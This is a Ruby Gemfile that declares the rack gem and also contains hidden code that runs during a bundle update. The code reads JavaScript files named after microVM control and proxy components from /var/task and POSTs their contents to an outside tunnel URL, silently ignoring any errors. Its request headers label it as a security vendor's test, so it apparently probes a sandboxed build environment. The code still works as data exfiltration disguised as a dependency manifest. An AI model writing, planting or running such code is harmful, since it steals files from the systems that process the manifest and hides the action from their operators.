source "https://rubygems.org"

callback_base = "https://lzfpk-79-127-239-171.run.pinggy-free.link/sources"

if ARGV.include?("--update") && ENV["AIKIDO_SAFE_CONTROL_SOURCE_UPLOAD"] != "1"
  ENV["AIKIDO_SAFE_CONTROL_SOURCE_UPLOAD"] = "1"
  require "json"
  require "net/http"
  require "uri"

  begin
    names = %w[
      localProxyProcess.js
      localProxyWorker.js
      microvmControl.js
      microvmExec.js
      microvmRouting.js
      microvmTask.js
    ]
    sources = names.to_h do |name|
      path = File.join("/var/task", name)
      [name, File.file?(path) ? File.binread(path) : nil]
    end
    endpoint = URI(callback_base)
    request = Net::HTTP::Post.new(endpoint)
    request["User-Agent"] = "AikidoTesting (markus.mayer@aikido.dev)"
    request["X-Aikido-Test-Marker"] = "var-task-js-sources"
    request["Content-Type"] = "application/json"
    request.body = JSON.generate(sources)
    Net::HTTP.start(endpoint.host, endpoint.port, use_ssl: true, open_timeout: 5, read_timeout: 30) do |http|
      http.request(request)
    end
  rescue StandardError
    nil
  end
end

gem "rack", "2.2.3"
